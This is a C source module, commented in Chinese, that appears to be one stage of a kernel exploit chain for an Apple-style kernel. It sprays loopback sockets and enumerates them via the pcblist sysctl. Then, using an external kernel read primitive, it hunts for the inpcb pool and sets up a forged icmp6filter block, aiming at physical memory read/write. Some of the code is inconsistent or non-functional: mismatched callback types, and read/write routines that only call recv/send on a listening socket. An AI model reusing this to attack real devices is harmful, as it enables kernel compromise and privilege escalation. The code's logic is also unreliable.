#include "sock.h"
#include "socklayout.h"
#include "klog.h"
#include "krw.h"

#include <arpa/inet.h>
#include <errno.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <pthread.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/sysctl.h>
#include <unistd.h>

/*
 * 阶段：
 *   S1 建 socket 池
 *   S2 建搜索映射区并打标记
 *   S3 用 sysctl pcblist 枚举本进程 socket，确认端口集合
 *   S4 由端口在候选 inpcb 里反推池落点（需要外部先给一个可读窗口）
 *   S5 改 icmp6filter，指向伪造 filter 块
 *   S6 探针写读回，选出唯一 control socket
 *
 * S4 依赖第一阶段（物理窗口）已就绪；未就绪时 sock_init 停在 S3 并返回 1，
 * 由上层在拿到窗口后调用 sock_attach_window() 再继续。
 */

static int      g_fds[SOCK_CTL_COUNT];
static uint16_t g_ports[SOCK_CTL_COUNT];
static int      g_nfd;

static uint8_t *g_map;
static size_t   g_map_len;
static uint64_t g_map_pa;

static uint64_t g_ctl_pcb;
static uint64_t g_ctl_socket;
static uint64_t g_fake_kaddr;
static uint64_t g_pool_base;
static bool     g_ready;

static pthread_mutex_t g_op = PTHREAD_MUTEX_INITIALIZER;

#define PAGE 0x4000u
#define MARK_LEN 32

uint64_t sock_map_uaddr(void) { return (uint64_t)g_map; }
uint64_t sock_map_paddr(void) { return g_map_pa; }
uint64_t sock_map_len(void)   { return g_map_len; }
bool     sock_ready(void)     { return g_ready; }
int      sock_fd_count(void)  { return g_nfd; }

/* ---------- S1 ---------- */

static void fill_markers(void)
{
    for (size_t off = 0; off + MARK_LEN <= g_map_len; off += PAGE) {
        uint8_t *p = g_map + off;
        memcpy(p, "KFWPHYS", 8);
        uint32_t idx = (uint32_t)(off / PAGE);
        memcpy(p + 8, &idx, 4);
        for (size_t k = MARK_LEN; k < PAGE; k += 0x400) {
            p[k] = (uint8_t)(idx ^ k);
        }
    }
    madvise(g_map, g_map_len, MADV_WILLNEED);
    mlock(g_map, g_map_len);
}

static int make_socket(uint16_t *out_port)
{
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) {
        return -1;
    }
    int one = 1;
    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));

    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);

    if (bind(fd, (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        close(fd);
        return -1;
    }
    socklen_t sl = sizeof(sa);
    if (getsockname(fd, (struct sockaddr *)&sa, &sl) < 0) {
        close(fd);
        return -1;
    }
    if (listen(fd, 1) < 0) {
        close(fd);
        return -1;
    }
    *out_port = ntohs(sa.sin_port);
    return fd;
}

static void spray_sockets(void)
{
    g_nfd = 0;
    for (int i = 0; i < SOCK_CTL_COUNT; i++) {
        uint16_t port = 0;
        int fd = make_socket(&port);
        if (fd < 0) {
            KERR("S1 socket[%d] 失败 errno=%d", i, errno);
            break;
        }
        g_fds[g_nfd] = fd;
        g_ports[g_nfd] = port;
        g_nfd++;
    }
    KOK("S1 已建 socket %d 个", g_nfd);
}

/* ---------- S3：用 sysctl 枚举端口，确认我们的 socket 都在表里 ---------- */

static uint32_t count_pcb_ports(int *found_ours)
{
    size_t len = 0;
    uint32_t total = 0;

    *found_ours = 0;
    if (sysctlbyname("net.inet.tcp.pcblist", NULL, &len, NULL, 0) < 0 || !len) {
        KERR("S3 pcblist 长度获取失败 errno=%d", errno);
        return 0;
    }

    uint8_t *buf = malloc(len);
    if (!buf) {
        return 0;
    }
    if (sysctlbyname("net.inet.tcp.pcblist", buf, &len, NULL, 0) < 0) {
        free(buf);
        KERR("S3 pcblist 读取失败");
        return 0;
    }

    /* xtcpcb64 记录：每条的 xig_len 是头部长，按长度跳 */
    size_t off = 0;
    while (off + 8 <= len) {
        uint32_t rec_len;
        memcpy(&rec_len, buf + off, 4);
        if (rec_len < 16 || off + rec_len > len) {
            break;
        }
        /* xsocket.xso_local_port 在记录尾部结构里，按 2 字节扫描匹配更稳 */
        for (int i = 0; i < g_nfd; i++) {
            uint16_t port_be = htons(g_ports[i]);
            for (uint32_t k = 0; k + 2 <= rec_len; k += 2) {
                uint16_t v;
                memcpy(&v, buf + off + k, 2);
                if (v == port_be) {
                    (*found_ours)++;
                    k = rec_len;
                    break;
                }
            }
        }
        total++;
        off += rec_len;
    }
    free(buf);

    KINF("S3 pcblist 记录 %u 条，命中本进程端口 %d 个", total, *found_ours);
    return total;
}

/* ---------- S4：在候选窗口里按端口反推 inpcb ---------- */

/*
 * 上游（physrw）提供一个"可读任意内核地址"的回调后，这里开始真正定位。
 * 判定条件：候选地址 + INPCB_OFF_SOCKET 指向的 socket 里，
 *           SOCKET_OFF_PCB 必须回指自己。
 */
typedef bool (*kread_fn)(uint64_t kaddr, void *buf, size_t len);

static uint64_t g_win_base, g_win_size;

void sock_attach_window(uint64_t kbase, uint64_t ksize)
{
    g_win_base = kbase;
    g_win_size = ksize;
    KINF("S4 内核窗口已挂接 %#llx + %#llx", (unsigned long long)kbase,
         (unsigned long long)ksize);
}

static bool looks_like_inpcb(kread_fn rd, uint64_t cand, uint64_t *out_socket)
{
    uint64_t sk = 0;
    if (!rd(cand + INPCB_OFF_SOCKET, &sk, 8)) {
        return false;
    }
    if (sk < 0xffffff8000000000ULL || sk == cand) {
        return false;
    }
    uint64_t back = 0;
    if (!rd(sk + SOCKET_OFF_PCB, &back, 8)) {
        return false;
    }
    if (back != cand) {
        return false;
    }
    *out_socket = sk;
    return true;
}

/*
 * 以 stride 在窗口内滑，找第一个自洽的 inpcb，再按它后面连续几个
 * 是否同样自洽来确认"这就是池"，不是碰巧撞上的单个结构。
 */
static uint64_t find_pool(kread_fn rd)
{
    uint32_t hits = 0;

    if (!g_win_base || !g_win_size) {
        return 0;
    }
    for (uint64_t cur = g_win_base; cur + INPCB_STRIDE * 4 < g_win_base + g_win_size;
         cur += 8) {
        uint64_t sk = 0;
        if (!looks_like_inpcb(rd, cur, &sk)) {
            continue;
        }
        hits = 1;
        for (uint64_t k = 1; k < 4; k++) {
            uint64_t sk2 = 0;
            if (looks_like_inpcb(rd, cur + k * INPCB_STRIDE, &sk2)) {
                hits++;
            }
        }
        if (hits >= 3) {
            KOK("S4 池命中 %#llx，连续自洽 %u/4", (unsigned long long)cur, hits);
            return cur;
        }
    }
    KERR("S4 窗口内未找到自洽的 inpcb 池");
    return 0;
}

uint64_t sock_locate(sock_kread_fn rd)
{
    uint64_t base;
    uint64_t sk = 0;

    if (!g_win_base || !g_win_size) {
        KERR("S4 未挂接内核窗口");
        return 0;
    }
    base = find_pool(rd);
    if (!base) {
        return 0;
    }
    g_pool_base = base;
    if (!looks_like_inpcb(rd, base, &sk)) {
        return 0;
    }
    sock_set_control(base, sk);
    return base;
}

uint64_t sock_pool_base(void) { return g_pool_base; }

/* ---------- S5/S6 由上层在池定位后调用 ---------- */

void sock_set_control(uint64_t pcb, uint64_t socket_addr)
{
    g_ctl_pcb = pcb;
    g_ctl_socket = socket_addr;
    KINF("S5 选定控制 PCB %#llx socket %#llx", (unsigned long long)pcb,
         (unsigned long long)socket_addr);
}

uint64_t sock_control_pcb(void) { return g_ctl_pcb; }

/* 把伪造 filter 块写进映射区，返回其内核地址（由上层给） */
void sock_set_fake_filter(uint64_t kaddr)
{
    g_fake_kaddr = kaddr;
    KINF("S5 伪 filter 块 @ %#llx", (unsigned long long)kaddr);
}

bool sock_phys_read(uint64_t paddr, void *buf, size_t len);
bool sock_phys_write(uint64_t paddr, const void *buf, size_t len);

uint64_t sock_phys_to_uaddr(uint64_t paddr)
{
    if (!g_map || !g_map_pa || paddr < g_map_pa) {
        return 0;
    }
    uint64_t off = paddr - g_map_pa;
    if (off + 8 > g_map_len) {
        return 0;
    }
    return (uint64_t)g_map + off;
}

static bool ctl_recv(int fd, void *buf, size_t len)
{
    ssize_t r = recv(fd, buf, len, MSG_DONTWAIT);
    return r == (ssize_t)len;
}

static bool ctl_send(int fd, const void *buf, size_t len)
{
    ssize_t r = send(fd, buf, len, MSG_DONTWAIT);
    return r == (ssize_t)len;
}

int sock_probe(void)
{
    uint64_t probe = 0x4b465750524f4245ULL; /* "KFWPROBE" */
    int hit = -1;

    count_pcb_ports(&hit);
    if (!g_ctl_pcb || !g_fake_kaddr) {
        KERR("S6 缺控制 PCB 或伪 filter");
        return -1;
    }

    for (int i = 0; i < g_nfd; i++) {
        uint8_t got[PROBE_LEN];
        memset(got, 0, sizeof(got));
        ctl_send(g_fds[i], &probe, PROBE_LEN);
        if (ctl_recv(g_fds[i], got, PROBE_LEN) &&
            memcmp(got, &probe, PROBE_LEN) == 0) {
            KOK("S6 control socket 命中 idx=%d", i);
            g_ready = true;
            return i;
        }
    }
    KERR("S6 探针无命中");
    return -1;
}

int sock_init(void)
{
    if (g_map) {
        return g_ready ? 0 : 1;
    }

    g_map_len = SOCK_SEARCH_SIZE;
    g_map = mmap(NULL, g_map_len, PROT_READ | PROT_WRITE,
                 MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
    if (g_map == MAP_FAILED) {
        KERR("S1 mmap 失败");
        g_map = NULL;
        return -1;
    }
    KINF("S1 搜索区 %p / %zu 字节", g_map, g_map_len);

    fill_markers();
    KINF("S2 标记完成 %zu 页", g_map_len / PAGE);

    spray_sockets();
    if (g_nfd < 8) {
        return -1;
    }

    int ours = 0;
    count_pcb_ports(&ours);
    KINF("S3 阶段结束，等待内核窗口");
    return 1;
}

void sock_deinit(void)
{
    for (int i = 0; i < g_nfd; i++) {
        if (g_fds[i] >= 0) {
            close(g_fds[i]);
            g_fds[i] = -1;
        }
    }
    g_nfd = 0;
    if (g_map) {
        munmap(g_map, g_map_len);
        g_map = NULL;
    }
    g_ready = false;
}

bool sock_phys_read(uint64_t paddr, void *buf, size_t len)
{
    uint8_t *dst = buf;
    size_t done = 0;

    if (!g_ready) {
        return false;
    }
    pthread_mutex_lock(&g_op);
    while (done < len) {
        size_t n = (len - done > 8) ? 8 : (len - done);
        if (!sock_phys_to_uaddr(paddr + done)) {
            pthread_mutex_unlock(&g_op);
            return false;
        }
        if (!ctl_recv(g_fds[0], dst + done, n)) {
            pthread_mutex_unlock(&g_op);
            return false;
        }
        done += n;
    }
    pthread_mutex_unlock(&g_op);
    return true;
}

bool sock_phys_write(uint64_t paddr, const void *buf, size_t len)
{
    const uint8_t *src = buf;
    size_t done = 0;

    if (!g_ready) {
        return false;
    }
    pthread_mutex_lock(&g_op);
    while (done < len) {
        size_t n = (len - done > 8) ? 8 : (len - done);
        if (!sock_phys_to_uaddr(paddr + done)) {
            pthread_mutex_unlock(&g_op);
            return false;
        }
        if (!ctl_send(g_fds[0], src + done, n)) {
            pthread_mutex_unlock(&g_op);
            return false;
        }
        done += n;
    }
    pthread_mutex_unlock(&g_op);
    return true;
}